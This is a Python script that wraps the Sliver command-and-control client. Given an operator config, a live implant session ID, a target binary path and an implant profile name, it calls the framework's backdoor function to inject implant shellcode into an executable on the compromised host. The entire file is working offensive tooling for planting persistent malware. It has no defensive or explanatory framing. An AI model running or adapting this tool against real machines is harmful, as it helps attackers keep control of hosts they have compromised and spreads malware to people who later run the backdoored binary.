#!/usr/bin/env python3
"""Backdoor a binary on the implant's host by injecting Sliver shellcode (session-only)."""

import argparse, asyncio, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from google.protobuf.json_format import MessageToDict
from tools._client import get_client, interact_session

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

def build_parser():
    p = argparse.ArgumentParser(description="Backdoor a binary on the implant's host (session-only).")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--session-id", required=True, help="Session ID (not beacon ID)")
    p.add_argument("--remote-path", required=True, help="Path to the binary to backdoor")
    p.add_argument("--profile-name", required=True, help="Implant profile name to inject")
    return p

async def run(args):
    client = await get_client(args.config) if args.config else await get_client()
    session = await interact_session(client, args.session_id)
    result = await session.backdoor(remote_path=args.remote_path, profile_name=args.profile_name)
    print(json.dumps(_pb(result), indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
